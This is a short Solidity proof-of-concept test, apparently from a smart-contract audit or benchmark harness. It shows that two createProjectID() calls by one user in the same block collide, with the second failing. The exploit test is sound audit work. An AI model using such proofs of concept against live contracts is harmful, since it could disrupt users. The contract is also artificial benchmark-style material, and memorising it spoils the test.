// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xB0B);
        bytes memory data = abi.encodeWithSignature("createProjectID()");

        vm.prank(user);
        bool okBefore = _probe("sameBlockCreateProjectID", address(blueprint), data);
        assertTrue(okBefore, "first createProjectID failed");

        vm.prank(user);
        bool okAfter = _probe("sameBlockCreateProjectID", address(blueprint), data);
        assertFalse(okAfter, "second createProjectID succeeded; same-block collision absent");
    }
}
